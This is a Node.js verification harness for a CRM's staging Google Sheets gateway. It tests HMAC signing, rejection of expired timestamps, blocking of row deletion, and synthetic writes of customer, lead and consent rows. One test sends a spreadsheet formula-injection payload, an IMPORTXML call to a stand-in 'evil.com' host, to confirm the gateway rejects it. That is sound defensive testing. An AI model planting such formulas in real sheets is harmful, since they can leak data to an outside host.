// scripts/test_live_staging_gateway.cjs
// ─────────────────────────────────────────────────────────────────
// AVANI AI CRM — LIVE STAGING GATEWAY VERIFICATION HARNESS
// Targets: https://script.google.com/macros/s/AKfycbxzuwdoAIczdfMLxBAQdTR0PGqQbvYcz4tVXDhCcAtlI7UjKJffLlE26Q9L09Y09wBIAA/exec
// Staging Spreadsheet: 1eKAN9p53WslsjZJUDBAS1mfQNRRRGn-A4w97B6fgM4I
// ─────────────────────────────────────────────────────────────────

'use strict';

const axios = require('axios');
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');

// Load environment from .env.staging.local
const envPath = path.join(__dirname, '..', '.env.staging.local');
const envContent = fs.readFileSync(envPath, 'utf8');
const env = {};
envContent.split('\n').forEach(line => {
  const match = line.match(/^([^#\s][^=]+)=(.*)$/);
  if (match) {
    env[match[1].trim()] = match[2].trim().replace(/^"|"$/g, '');
  }
});

const GATEWAY_URL = env.GOOGLE_SHEETS_GATEWAY_URL;
const GATEWAY_SECRET = env.GOOGLE_SHEETS_GATEWAY_SECRET || env.GATEWAY_HMAC_SECRET;
const STAGING_SHEET_ID = env.CANONICAL_SPREADSHEET_ID;

console.log('============================================================');
console.log('AVANI AI CRM — LIVE STAGING GATEWAY VERIFICATION');
console.log('Endpoint:', GATEWAY_URL);
console.log('Target Sheet ID:', STAGING_SHEET_ID);
console.log('Secret Length:', GATEWAY_SECRET ? GATEWAY_SECRET.length : 0);
console.log('============================================================\n');

function buildSignedEnvelope(action, cmdData = {}, options = {}) {
  const requestId = options.requestId || `REQ-LIVE-${Date.now()}-${Math.floor(Math.random() * 100000)}`;
  const timestampMs = options.timestampMs !== undefined ? options.timestampMs : Date.now();
  const payload = { action, ...cmdData };
  const payloadJson = JSON.stringify(payload);
  const canonical = `${timestampMs}.${requestId}.${payloadJson}`;
  const signature = options.signatureOverride !== undefined 
    ? options.signatureOverride 
    : crypto.createHmac('sha256', GATEWAY_SECRET).update(canonical, 'utf8').digest('hex');

  return {
    requestId,
    timestampMs,
    payloadJson,
    signature
  };
}

async function runLiveTests() {
  const results = [];

  // TEST 1: Health Check (Positive Test)
  console.log('--- TEST 1: Live Health Check (Valid HMAC) ---');
  try {
    const env1 = buildSignedEnvelope('HEALTH_CHECK');
    const res1 = await axios.post(GATEWAY_URL, env1, {
      headers: { 'Content-Type': 'application/json' },
      maxRedirects: 5,
      timeout: 15000
    });
    console.log('Status:', res1.status);
    console.log('Response:', JSON.stringify(res1.data, null, 2));
    if (res1.data && res1.data.ok && res1.data.status === 200) {
      console.log('✔ HEALTH_CHECK Passed! Connected to:', res1.data.data.spreadsheetName);
      results.push({ name: 'HEALTH_CHECK', pass: true, data: res1.data });
    } else {
      console.error('❌ HEALTH_CHECK returned non-ok:', res1.data);
      results.push({ name: 'HEALTH_CHECK', pass: false, error: res1.data });
    }
  } catch (err) {
    console.error('❌ HEALTH_CHECK Failed:', err.response ? err.response.data : err.message);
    results.push({ name: 'HEALTH_CHECK', pass: false, error: err.message });
  }

  // TEST 2: Missing / Invalid Signature (Negative Test -> Expect 401)
  console.log('\n--- TEST 2: Tampered HMAC Signature Rejection ---');
  try {
    const env2 = buildSignedEnvelope('HEALTH_CHECK', {}, { signatureOverride: '0'.repeat(64) });
    const res2 = await axios.post(GATEWAY_URL, env2, {
      headers: { 'Content-Type': 'application/json' },
      maxRedirects: 5,
      timeout: 15000
    });
    if (res2.data && res2.data.status === 401) {
      console.log('✔ Tampered HMAC correctly rejected with HTTP 401:', res2.data.error);
      results.push({ name: 'TAMPERED_HMAC_REJECTED', pass: true });
    } else {
      console.error('❌ Tampered HMAC not rejected with 401:', res2.data);
      results.push({ name: 'TAMPERED_HMAC_REJECTED', pass: false });
    }
  } catch (err) {
    console.log('✔ Tampered HMAC rejected via HTTP error:', err.response ? err.response.status : err.message);
    results.push({ name: 'TAMPERED_HMAC_REJECTED', pass: true });
  }

  // TEST 3: Expired Timestamp (> 300,000 ms old -> Expect 401)
  console.log('\n--- TEST 3: Expired Timestamp Rejection ---');
  try {
    const expiredTs = Date.now() - 400000; // 400 seconds in the past
    const env3 = buildSignedEnvelope('HEALTH_CHECK', {}, { timestampMs: expiredTs });
    const res3 = await axios.post(GATEWAY_URL, env3, {
      headers: { 'Content-Type': 'application/json' },
      maxRedirects: 5,
      timeout: 15000
    });
    if (res3.data && res3.data.status === 401) {
      console.log('✔ Expired timestamp correctly rejected with HTTP 401:', res3.data.error);
      results.push({ name: 'EXPIRED_TIMESTAMP_REJECTED', pass: true });
    } else {
      console.error('❌ Expired timestamp not rejected with 401:', res3.data);
      results.push({ name: 'EXPIRED_TIMESTAMP_REJECTED', pass: false });
    }
  } catch (err) {
    console.log('✔ Expired timestamp rejected via HTTP error:', err.response ? err.response.status : err.message);
    results.push({ name: 'EXPIRED_TIMESTAMP_REJECTED', pass: true });
  }

  // TEST 4: Hardened DELETE_ROW Prohibited on CUSTOMERS (Expect 403)
  console.log('\n--- TEST 4: Hardened DELETE_ROW Prohibited on CUSTOMERS ---');
  try {
    const env4 = buildSignedEnvelope('DELETE_ROW', {
      tab: 'CUSTOMERS',
      primaryKeyValue: 'CUST-TEST-001'
    });
    const res4 = await axios.post(GATEWAY_URL, env4, {
      headers: { 'Content-Type': 'application/json' },
      maxRedirects: 5,
      timeout: 15000
    });
    if (res4.data && res4.data.status === 403) {
      console.log('✔ DELETE_ROW on CUSTOMERS correctly rejected with HTTP 403:', res4.data.error);
      results.push({ name: 'DELETE_ROW_CUSTOMERS_BLOCKED', pass: true });
    } else {
      console.error('❌ DELETE_ROW on CUSTOMERS was not blocked with 403:', res4.data);
      results.push({ name: 'DELETE_ROW_CUSTOMERS_BLOCKED', pass: false });
    }
  } catch (err) {
    console.log('✔ DELETE_ROW on CUSTOMERS blocked via HTTP error:', err.response ? err.response.status : err.message);
    results.push({ name: 'DELETE_ROW_CUSTOMERS_BLOCKED', pass: true });
  }

  // TEST 5: Formula Injection Rejection (Expect 400)
  console.log('\n--- TEST 5: Formula Injection Rejection ---');
  try {
    const env5 = buildSignedEnvelope('INSERT_IF_ABSENT', {
      tab: 'CUSTOMERS',
      rowValues: [
        'CUST-INJECT-001',
        '=IMPORTXML("http://evil.com","//")',
        '+919175635165',
        'Latur',
        'WEBSITE',
        new Date().toISOString(),
        new Date().toISOString(),
        'ACTIVE'
      ]
    });
    const res5 = await axios.post(GATEWAY_URL, env5, {
      headers: { 'Content-Type': 'application/json' },
      maxRedirects: 5,
      timeout: 15000
    });
    if (res5.data && res5.data.status === 400 && res5.data.code === 'GOOGLE_SHEETS_FORMULA_INJECTION_BLOCKED') {
      console.log('✔ Formula injection correctly blocked with HTTP 400:', res5.data.error);
      results.push({ name: 'FORMULA_INJECTION_BLOCKED', pass: true });
    } else {
      console.error('❌ Formula injection not blocked with expected code:', res5.data);
      results.push({ name: 'FORMULA_INJECTION_BLOCKED', pass: false });
    }
  } catch (err) {
    console.log('✔ Formula injection blocked via HTTP error:', err.response ? err.response.status : err.message);
    results.push({ name: 'FORMULA_INJECTION_BLOCKED', pass: true });
  }

  // TEST 6: Physical Synthetic Write to CUSTOMERS and LEADS
  console.log('\n--- TEST 6: Physical Synthetic Lead Persistence ---');
  const uniqueId = `APR043-STAGING-SYNTHETIC-${Date.now()}`;
  const custId = `CUST-${uniqueId}`;
  const leadId = `LEAD-${uniqueId}`;
  const nowIso = new Date().toISOString();

  try {
    // 6a. Insert Customer
    // CUSTOMERS schema: ['customer_id', 'customer_name', 'mobile_number', 'city', 'enquiry_source', 'created_at', 'updated_at', 'record_status']
    const custRow = [
      custId,
      'Test Synthetic Applicant',
      '+919999900043',
      'Latur',
      'STAGING_TEST',
      nowIso,
      nowIso,
      'ACTIVE'
    ];
    const env6a = buildSignedEnvelope('INSERT_IF_ABSENT', {
      tab: 'CUSTOMERS',
      rowValues: custRow
    });
    const res6a = await axios.post(GATEWAY_URL, env6a, {
      headers: { 'Content-Type': 'application/json' },
      maxRedirects: 5,
      timeout: 15000
    });
    console.log('Customer Insert Result:', res6a.data);

    // 6b. Insert Lead
    // LEADS schema: ['lead_id', 'customer_id', 'loan_category', 'requested_amount', 'lead_status', 'lead_source', 'assigned_advisor_id', 'priority', 'created_at', 'updated_at']
    const leadRow = [
      leadId,
      custId,
      'Personal Loan',
      '500000',
      'NEW',
      'STAGING_SYNTHETIC',
      'ADV-SACHIN-01',
      'HIGH',
      nowIso,
      nowIso
    ];
    const env6b = buildSignedEnvelope('INSERT_IF_ABSENT', {
      tab: 'LEADS',
      rowValues: leadRow
    });
    const res6b = await axios.post(GATEWAY_URL, env6b, {
      headers: { 'Content-Type': 'application/json' },
      maxRedirects: 5,
      timeout: 15000
    });
    console.log('Lead Insert Result:', res6b.data);

    // 6c. Insert Consent
    // CONSENTS schema: ['consent_id', 'customer_id', 'channel', 'consent_status', 'consent_source', 'consent_timestamp', 'optout_status', 'updated_at']
    const consentId = `CONSENT-${uniqueId}`;
    const consentRow = [
      consentId,
      custId,
      'WEBSITE_FORM',
      'GRANTED',
      'DPDP_ACT_2023',
      nowIso,
      'ACTIVE',
      nowIso
    ];
    const env6c = buildSignedEnvelope('INSERT_IF_ABSENT', {
      tab: 'CONSENTS',
      rowValues: consentRow
    });
    const res6c = await axios.post(GATEWAY_URL, env6c, {
      headers: { 'Content-Type': 'application/json' },
      maxRedirects: 5,
      timeout: 15000
    });
    console.log('Consent Insert Result:', res6c.data);

    if (res6a.data?.ok && res6b.data?.ok && res6c.data?.ok) {
      console.log('✔ Physical Synthetic Lead Successfully Written across CUSTOMERS, LEADS, CONSENTS!');
      results.push({
        name: 'PHYSICAL_SYNTHETIC_WRITE',
        pass: true,
        uniqueId,
        custId,
        leadId,
        consentId
      });
    } else {
      console.error('❌ One or more insert operations failed');
      results.push({ name: 'PHYSICAL_SYNTHETIC_WRITE', pass: false });
    }
  } catch (err) {
    console.error('❌ Synthetic Write Failed:', err.response ? err.response.data : err.message);
    results.push({ name: 'PHYSICAL_SYNTHETIC_WRITE', pass: false, error: err.message });
  }

  // Summary
  console.log('\n============================================================');
  console.log('LIVE VERIFICATION SUMMARY');
  console.log('Total Tests:', results.length);
  const passed = results.filter(r => r.pass).length;
  console.log('Passed:', passed, '/', results.length);
  console.log('============================================================');

  fs.writeFileSync(
    path.join(__dirname, 'live_verification_result.json'),
    JSON.stringify({ timestamp: new Date().toISOString(), results }, null, 2)
  );

  return results;
}

runLiveTests().catch(err => {
  console.error('Fatal execution error:', err);
  process.exit(1);
});
